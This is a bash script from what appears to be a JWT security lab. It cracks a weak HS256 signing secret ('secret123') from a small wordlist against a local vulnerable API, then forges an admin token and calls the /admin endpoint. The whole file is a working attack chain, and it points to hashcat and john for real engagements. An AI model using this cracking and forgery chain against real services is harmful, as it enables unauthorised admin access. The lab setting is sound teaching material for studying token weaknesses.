#!/usr/bin/env bash
# Attack #3 — HMAC weak-secret brute-force
#
# The vulnerable API signs tokens with HS256 and the secret "secret123", which
# appears in every common wordlist. Given a single real token, an offline
# dictionary attack recovers the secret in milliseconds. Once the secret is
# known, an attacker can mint arbitrary tokens.
#
# This script demonstrates the crack using a tiny builtin wordlist. In a real
# engagement you would feed the token to `hashcat -m 16500` or `john --format=HMAC-SHA256`.
#
# Target: vulnerable-api (default :4000).
set -euo pipefail
BASE="${BASE:-http://localhost:4000}"

b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

echo "[+] Logging in as alice to capture a real HS256 token..."
TOKEN=$(curl -sS -X POST "${BASE}/login" \
  -H 'content-type: application/json' \
  -d '{"username":"alice","password":"password123"}' | sed -E 's/.*"token":"([^"]+)".*/\1/')
echo "    token: $TOKEN"

IFS='.' read -r H P S <<<"$TOKEN"
SIGNING_INPUT="${H}.${P}"
EXPECTED_SIG="$S"

echo "[+] Trying a small wordlist..."
WORDS=("123456" "password" "letmein" "admin" "secret" "secret123" "hunter2" "qwerty")
CRACKED=""
for w in "${WORDS[@]}"; do
  CAND=$(printf '%s' "$SIGNING_INPUT" | openssl dgst -sha256 -mac HMAC -macopt "key:${w}" -binary | b64url)
  if [[ "$CAND" == "$EXPECTED_SIG" ]]; then
    CRACKED="$w"
    break
  fi
done

if [[ -z "$CRACKED" ]]; then
  echo "[-] not cracked"; exit 1
fi
echo "[+] Cracked secret: ${CRACKED}"
echo
echo "[+] Forging an admin token with the recovered secret..."
HEADER=$(printf '{"alg":"HS256","typ":"JWT"}' | b64url)
NOW=$(date +%s); EXP=$((NOW + 3600))
PAYLOAD=$(printf '{"sub":"admin","role":"admin","iat":%s,"exp":%s,"iss":"jwtseclab-vuln","aud":"jwtseclab-clients"}' "$NOW" "$EXP" | b64url)
SIG=$(printf '%s' "${HEADER}.${PAYLOAD}" | openssl dgst -sha256 -mac HMAC -macopt "key:${CRACKED}" -binary | b64url)
FORGED="${HEADER}.${PAYLOAD}.${SIG}"
echo "[+] Calling /admin with forged token..."
curl -sS -H "Authorization: Bearer ${FORGED}" "${BASE}/admin"
echo
